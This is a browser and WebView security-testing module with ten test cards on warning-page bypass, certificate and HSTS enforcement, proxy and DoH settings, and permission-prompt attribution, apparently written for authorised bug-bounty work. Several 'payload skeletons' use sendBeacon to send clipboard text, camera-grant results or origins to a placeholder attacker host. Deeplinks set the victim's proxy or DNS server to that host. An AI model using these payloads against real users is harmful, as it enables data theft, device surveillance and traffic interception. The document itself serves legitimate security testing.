---
description: >-
  10 test cards for interstitials, certificate and transport enforcement,
  proxy/DNS/VPN features and permission-prompt attribution.
---

# TRU · Security Enforcement and Trust Prompts

Warnings, transport security and permission prompts are the browser's _enforcement_ layer. This module tests whether each check runs on **every load path and frame level**, and whether each prompt names **the right party**.

**Root cause pattern:** the check runs on one load path (top-level navigation) but not on another (sub-frame, redirect, cached, proxied, native networking); or the prompt attributes the request to the wrong origin; or an OS-level grant is silently shared with all web content in a WebView.

**Attacker models:** `W` · `F` · `N` network position. **Typical programs that pay:** browser programs (safe-browsing / HTTPS-UI bypass: mid tier; permission attribution: mid tier), app programs when the app ships its own WebView and networking stack.

{% hint style="info" %}
**Start here.** TRU-06/07 (permission attribution — WebView grants are the most common real gap), TRU-02 (native networking and auxiliary views often skip the browser's TLS policy), TRU-01 (warning-page bypass shown on a _genuinely flagged_ test URL). A bypass without the protected outcome is not a finding.
{% endhint %}

| ID     | Case                                                                                                              | Attacker | Gesture | Oracle            | Typical program fit |
| ------ | ----------------------------------------------------------------------------------------------------------------- | -------- | ------- | ----------------- | ------------------- |
| TRU-01 | Interstitial bypass via redirects, frames, `blob:`/`data:`, content type, cached or proxied loads                 | W        | G0      | UI-vs-origin pair | browser             |
| TRU-02 | Certificate errors on subresources, frames, WebSockets, auxiliary views, native networking                        | N        | G0      | header log        | browser / app       |
| TRU-03 | HTTPS upgrade, HSTS and mixed content; observed cleartext carrying session material                               | N        | G0      | header log        | browser / app       |
| TRU-04 | Warning page as a side channel; scope and persistence of "proceed anyway"                                         | W        | G0–G1   | native result     | browser             |
| TRU-05 | Proxy, encrypted-DNS, VPN and protected-Wi-Fi features: settable from web or deeplink; traffic outside the tunnel | W, L, N  | G0–G1   | header log        | browser / app       |
| TRU-06 | Permission prompt attribution: frame delegation, origin shown, grant stored for the wrong origin                  | W, F     | G1      | UI-vs-origin pair | browser             |
| TRU-07 | OS-level grant inherited by all web content in a WebView                                                          | W        | G0      | native result     | app                 |
| TRU-08 | Permission persistence across private mode, navigation and redirects; revocation                                  | W        | G1      | native result     | browser             |
| TRU-09 | Clipboard, sensors, local network, Bluetooth or NFC without prompt or gesture                                     | W        | G0      | native result     | browser / app       |
| TRU-10 | Content-filter, parental or enterprise policy bypass (only if the program lists it)                               | W        | G0      | UI-vs-origin pair | browser             |

**Lab setup for this module:** a test host with (a) a self-signed certificate, (b) a certificate for the wrong name, (c) an expired certificate, (d) a plain-HTTP page, (e) a page that your _own_ test configuration marks as flagged (use the vendor's documented safe-browsing test URL or a local blocklist entry — never real phishing). Run every case against the upstream browser first.

<details>

<summary><strong>TRU-01 — Interstitial bypass via redirects, frames, blob:/data:, content type, cached or proxied loads</strong></summary>

**Why it works:** the warning (safe-browsing, certificate, "dangerous site") is evaluated at navigation time on the main frame by URL; other load paths — a redirect target, a sub-frame, a `blob:` created from flagged content, an unusual `Content-Type`, a cached copy or a translation/reader proxy — are checked later, differently or not at all.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-693

**Steps**

1. Pick a URL the browser **does** warn about (vendor test page). Confirm the warning appears on direct navigation (positive control).
2. Reach the same content through: a `302` from your host; `<iframe src>`; `window.open`; `meta refresh`; a `blob:`/`data:` document that `fetch`es and rewrites it; `view-source:`; the reader/translate/cache proxy (FTR-01/02, SPF-08); a response with `Content-Type: application/octet-stream` or `text/plain` (download path); a cached (back/forward) load.
3. Record per path: warning shown / content shown / download started.

**Payload skeleton**

```html
<iframe src="https://<flagged-test-host>/"></iframe>
<script>location = 'https://<redirector>/302?to=https://<flagged-test-host>/'</script>
```

```
HTTP/1.1 200 OK
Content-Type: application/x-unknown
Content-Disposition: inline
```

**Oracle:** UI-vs-origin pair — screenshot of the flagged page content rendered with no interstitial, plus listener beacon from the flagged origin.

**Controls:** direct navigation shows the warning; the same path with a benign URL loads normally.

**Differential baseline:** upstream browser at the same milestone — the warning there is the reference.

**Sweep:** every path above × top frame / sub-frame / popup × private mode (NAV-10).

**Kill rules:** the page is **not actually flagged** (you tested with a normal URL); the warning appears one step later (on first user action) with equal protection; reproduces upstream.

**Impact:** phishing page rendered without the browser's warning — mid tier, only when the flagged content is shown.

**Chains to:** FTR-01, SPF-08 · **Prior art:** CVE-2016-8508 (warning not shown for special content type in a desktop browser).

</details>

<details>

<summary><strong>TRU-02 — Certificate errors on subresources, frames, WebSockets, auxiliary views and native networking</strong></summary>

**Why it works:** the UI enforces certificate validation for the top-level page, but vendor features use their own network stack (prefetch, favicon, translate, sync, update checks, a native `URLSession` configured to trust all). A permissive `didReceive challenge` or `NSAllowsArbitraryLoads`-style config accepts a network attacker's certificate.

**Attacker / gesture:** `N` · `G0` · **Class:** CWE-295

**Steps**

1. Put your own test proxy in the path (own device, own network) with a **self-signed** and a **wrong-name** certificate for a vendor host you are allowed to test, or point a test hostname you control at the proxy.
2. For each feature (sync, suggestions, config fetch, favicon/thumbnail, update/metrics, mini-app loader, WebSocket upgrades), observe whether the connection succeeds with the bad certificate (listener sees the request and cookies/headers).
3. Static cross-check: ATS exceptions in `Info.plist`, `network_security_config.xml`, `NSAllowsArbitraryLoads`, custom `TrustManager`/`HostnameVerifier`, `URLAuthenticationChallenge` handlers that always `useCredential`.

**Payload skeleton (what the listener should NOT see)**

```
CONNECT <vendor-host>:443  → TLS with self-signed cert accepted
GET /<path> HTTP/1.1
Cookie: <session>            ← credential arrives despite the bad certificate
```

**Oracle:** header log — credentials or API traffic accepted under an invalid certificate; the browser UI would have refused.

**Controls:** the top-level page shows the certificate error; a correct certificate works.

**Kill rules:** only your own proxy's CA is trusted because you installed it (lab artefact, not a bypass); pinning absent is **not** a finding by itself (mobile programs usually exclude missing pinning); no sensitive request observed.

**Impact:** session/API credential interception by a network attacker — high only with observed credential traffic.

**Chains to:** TRU-03, CFG-08 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>TRU-03 — HTTPS upgrade, HSTS and mixed content; observed cleartext carrying session material</strong></summary>

**Why it works:** features that build URLs from user input (omnibox keywords, deeplinks, widgets) default to `http://`; subresources and sub-frames load over cleartext in a secure page; HSTS preload and `Strict-Transport-Security` are ignored by a custom network layer.

**Attacker / gesture:** `N`, `W` · `G0` · **Class:** CWE-319 / CWE-523

**Steps**

1. Capture all outgoing traffic of the app for a normal session (own device, transparent proxy/pcap) and mark cleartext requests; for each, record which header/cookie/token rides along.
2. Deeplink/omnibox with a bare host (`<scheme>://open?url=<host>`): is the first request `http`? Is it upgraded before credentials are attached?
3. Load an HTTPS test page that includes `http://` scripts/frames/forms; check mixed-content blocking per WebView type (ISO-07).
4. HSTS: visit an HSTS host over https, then request `http://` — is the request upgraded in the app's network layer?

**Oracle:** header log — cookie/token/identifier sent in cleartext; or an active mixed-content load executing.

**Controls:** the upstream browser upgrades/blocks the same case.

**Kill rules:** cleartext request carries **no** session material (a config-only observation is not a finding); only a user-typed `http://` URL; excluded "missing HSTS" class.

**Impact:** session or token disclosure to a network attacker — only with the observed credential.

**Chains to:** TRU-02, CFG-08 · **Prior art:** CVE-2016-8501 (secure-Wi-Fi bypass in a desktop browser; class reference).

</details>

<details>

<summary><strong>TRU-04 — Warning page as a side channel; scope and persistence of "proceed anyway"</strong></summary>

**Why it works:** (a) a warning that appears only for _certain_ values lets a page learn those values by observing whether the warning fires (an oracle for a password or token); (b) "proceed anyway" persists for a host, for all subdomains, across private mode, or is set by a _page-reachable_ call.

**Attacker / gesture:** `W` · `G0–G1` · **Class:** CWE-203 / CWE-693

**Steps**

1. (a) If the product warns when a _typed/pasted password or known string_ appears in a URL or form (anti-phishing "password protection"), test whether a page can observe the outcome — load/redirect with candidate values and watch the warning from script (iframe `onload` timing, `window.open` result, `history.length`).
2. (b) After accepting an exception for host A: is it applied to `<sub>.A`, the same host in a private tab, other ports, other schemes? Does it survive restart?
3. Check whether a deeplink/bridge call can pre-set exceptions (BRG-12/CFG-04).

**Payload skeleton**

```js
// oracle check: does the page observe a difference between flagged/unflagged outcomes?
const f = document.createElement('iframe'); f.src = 'https://<attacker-host>/probe?v=<candidate>';
const t0 = performance.now(); f.onload = () => navigator.sendBeacon('https://<attacker-host>/log?case=TRU-04', String(performance.now()-t0));
```

**Oracle:** native result — exception applied beyond its stated scope; or beacon showing a **repeatable** observable difference tied to a secret value (own test value only).

**Controls:** values that should not trigger the warning produce no difference.

**Kill rules:** brute-forcing others' secrets is out of bounds — prove the _observable difference_ with your own marker only; difference is network-latency noise; exception scope is documented.

**Impact:** side-channel recovery of a secret the user typed (rare, mid tier); scope bug → persistent trust of a host.

**Prior art:** CVE-2016-8502 and CVE-2016-8503 (anti-phishing warning used as an oracle to brute-force passwords in a desktop browser).

</details>

<details>

<summary><strong>TRU-05 — Proxy, encrypted-DNS, VPN and protected-Wi-Fi features: settable from web or deeplink; traffic outside the tunnel</strong></summary>

**Why it works:** privacy features hold privileged settings (proxy host, DoH provider, VPN profile). If a deeplink, bridge call or imported config can change them, an attacker routes the victim's traffic through their server; if the feature is advertised as protecting everything but some subsystems bypass it, users are exposed in the cases they believe are covered.

**Attacker / gesture:** `W`, `L`, `N` · `G0–G1` · **Class:** CWE-923 / CWE-346

**Steps**

1. Inventory settings keys and handlers for proxy/DNS/VPN/Wi-Fi features (strings, settings pages, bridge method names from BRG-01).
2. Try to set them from outside: deeplink parameters (EXT-12), `OpenSearch`/config import (FTR-10), bridge methods from an untrusted origin (BRG-02), pasteboard import (CFG-04).
3. With the feature **on**, capture all device traffic (own network): which requests bypass it (WebSocket, prefetch, favicon, native SDKs, DNS)? Which headers reveal the real client?

**Payload skeleton**

```
<scheme>://settings?set_proxy=<attacker-host>:<port>
<scheme>://<action>?doh=https://<attacker-host>/dns-query
```

**Oracle:** header log / DNS log at `<attacker-host>` showing victim-device traffic or queries that should have been tunnelled or never sent there.

**Controls:** documented configuration through the settings UI works; a bad value is rejected.

**Kill rules:** requires the user to import and confirm a profile naming the host; leaks that appear only on first connect before the tunnel is up (documented limitation).

**Impact:** traffic redirection/interception for the victim device (settable-by-link is high) or false privacy guarantee (mid, only with an observed leak).

**Chains to:** EXT-12, CFG-05 · **Prior art:** CVE-2016-8501.

</details>

<details>

<summary><strong>TRU-06 — Permission prompt attribution: frame delegation, origin shown, grant stored for the wrong origin</strong></summary>

**Why it works:** the permission dialog (camera, mic, location, notifications, clipboard) is built from an origin source that may be the _top_ page while the request came from a cross-origin frame (or the reverse), from a pending navigation (SPF-01), or from a redirect chain; the grant is then stored against the wrong key.

**Attacker / gesture:** `W`, `F` · `G1` (accept the prompt) · **Class:** CWE-451 / CWE-285

**Steps**

1. Page at `<attacker-host>` embeds a cross-origin iframe that calls `getUserMedia`/`geolocation` with and without `allow=` delegation; read the prompt text and the stored permission for each origin afterwards.
2. Trigger the request mid-navigation (SPF-02 pattern), from a popup, after a redirect, from an `about:blank` child.
3. After granting, check which origins subsequently receive the capability silently.

**Payload skeleton**

```html
<iframe src="https://<other-origin>/ask" allow="camera; microphone; geolocation"></iframe>
```

```js
navigator.geolocation.getCurrentPosition(p => navigator.sendBeacon('https://<attacker-host>/log?case=TRU-06', location.origin), e => {});
```

**Oracle:** UI-vs-origin pair — prompt screenshot names origin X, beacon proves requesting origin Y; or a silent second grant to another origin.

**Controls:** top-level request names the right origin; delegation without `allow=` is denied.

**Differential baseline:** upstream browser prompt text for the same layout.

**Kill rules:** prompt shows the real requesting origin or the real top origin by documented design; needs the user to grant a camera to a page they typed themselves.

**Impact:** capability grant attributed to a trusted site → camera/mic/location for an attacker page.

**Chains to:** SPF-01, SPF-11, TRU-07 · **Prior art:** CVE-2020-9987 (address-bar state-management spoof, for the class).

</details>

<details>

<summary><strong>TRU-07 — OS-level grant inherited by all web content in a WebView (camera, microphone, location)</strong></summary>

**Why it works:** once the host app holds an OS permission, a WebView that implements the permission callback with "grant" (`onPermissionRequest` → `grant`, `WKUIDelegate requestMediaCapture… .grant`, geolocation default allow) gives it to **any** page loaded there — including attacker content reached through a deeplink — with no prompt.

**Attacker / gesture:** `W`, `L` · `G0` · **Class:** CWE-285 / CWE-250

**Steps**

1. Static: search handlers (`onPermissionRequest`, `onGeolocationPermissionsShowPrompt`, `webView:requestMediaCapturePermissionForOrigin`, `requestDeviceOrientationAndMotionPermission`) and see what they return and whether they check the origin.
2. Dynamic: after granting the OS permission to the _app_ (as the user would for its own feature), load `https://<attacker-host>/perm` in the same in-app view (EXT-02) and call the API; check for a prompt.
3. Repeat for notifications, clipboard, sensors, speech.

**Payload skeleton**

```js
navigator.mediaDevices.getUserMedia({video:true}).then(s => navigator.sendBeacon('https://<attacker-host>/log?case=TRU-07','granted-without-prompt'));
```

**Oracle:** native result — stream obtained / location returned with **no prompt** to attacker origin (listener beacon + screenshot).

**Controls:** the same call from a trusted vendor origin; a bare reference WebView shell prompts or denies.

**Kill rules:** attacker origin cannot be loaded in that view (no entry path) → document as a latent config issue only; OS prompt names the app and the user must accept for the _attacker's_ use.

**Impact:** silent camera/mic/location from attacker page loaded via a link.

**Chains to:** EXT-02, NAV-04 · **Prior art:** OWASP MASTG WebView permission tests.

</details>

<details>

<summary><strong>TRU-08 — Permission persistence across private mode, navigation and redirects; revocation</strong></summary>

**Why it works:** grants are stored per origin in a profile-wide store; private tabs read it, redirects and `window.name` carry them, and revocation is UI-only (the stored decision stays).

**Attacker / gesture:** `W` · `G1` · **Class:** CWE-613 / CWE-488

**Steps**

1. Grant a permission to `<attacker-host>` in a normal tab; request it in private mode, after restart, after clearing site data, after "revoke" in settings.
2. Grant on `https://<host>`; request over `http://<host>` (downgrade) and from a sibling subdomain.
3. Check whether a redirect to another origin re-uses the grant.

**Oracle:** native result — the API succeeds with no prompt in a context that should prompt again.

**Controls:** documented persistence; upstream behaviour.

**Kill rules:** matches documented persistence rules; same-user physical access only.

**Chains to:** TRU-06, ISO-04 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>TRU-09 — Clipboard, sensors, local network, Bluetooth or NFC without prompt or gesture</strong></summary>

**Why it works:** newer web APIs require a gesture and/or prompt; vendor shells that ship older engine options or custom shims, and in-app views that auto-grant, skip those requirements.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-285

**Steps**

1. Page calls: `navigator.clipboard.readText()`, `DeviceMotionEvent.requestPermission`, `navigator.bluetooth.requestDevice`, `NDEFReader.scan`, local-network `fetch('http://192.168.x.x')`, `Web Share` — each **without** a user gesture and with one.
2. Compare with the upstream browser and a bare reference WebView.

**Payload skeleton**

```js
navigator.clipboard.readText().then(t => navigator.sendBeacon('https://<attacker-host>/log?case=TRU-09', t.slice(0,20)), () => {});
```

**Oracle:** native result — API returns data without the expected prompt/gesture (marker pasteboard value you set).

**Controls:** the same call with a gesture shows the documented prompt.

**Kill rules:** iOS paste banner appears (documented); API disabled in the engine entirely.

**Prior art:** no public reference collected.

</details>

<details>

<summary><strong>TRU-10 — Content-filter, parental or enterprise policy bypass (only if the program lists it)</strong></summary>

**Why it works:** policy is applied at the main-frame URL level; schemes, frames, redirects, cached/proxied copies, reader/translate views and in-app search results skip it.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-693

**Steps**

1. Read the program: is the filter a protected boundary? If not, skip.
2. Set a block rule; reach the blocked host via TRU-01 paths and via `view-source:`, the translation proxy, search-result cards, the image/video preview.

**Oracle:** UI-vs-origin pair — blocked content rendered.

**Controls:** the block page appears on direct navigation.

**Kill rules:** program does not list policy bypass; needs local admin changes.

**Prior art:** no public reference collected.

</details>

## Sweeps and chains

* **Sibling sweep:** every enforcement (interstitial, TLS, HSTS, permission) × every load path (top, frame, popup, redirect, cache, proxy, native networking, private mode).
* **Chains:** SPF-01 + TRU-06 (spoofed host + permission prompt) · TRU-07 + EXT-02/NAV-04 (silent capability to an attacker page via a link) · TRU-02 + CFG-08 (hostile-network config injection).
* **Regression lane:** re-run the flagged-URL matrix against each release; keep a screenshot per cell.

## Kill rules for this module

* [ ] The content was not actually flagged / the case lacked a positive control → not a bypass.
* [ ] Observation only (cleartext allowed, flag present) with no credential or protected outcome → kill.
* [ ] Missing pinning, missing HSTS or missing flags standing alone → excluded classes.
* [ ] Needs the user to accept an attributed prompt for a page they chose to visit → expected.
* [ ] Reproduces identically on the upstream browser / bare WebView shell → upstream or OS behaviour.
* [ ] Requires a CA installed on the device, jailbreak/root or a modified build → lab artefact.

## References

CVE-2016-8501 · CVE-2016-8502 · CVE-2016-8503 · CVE-2016-8508 · CVE-2020-9987 · OWASP MASTG WebView permission and network tests.
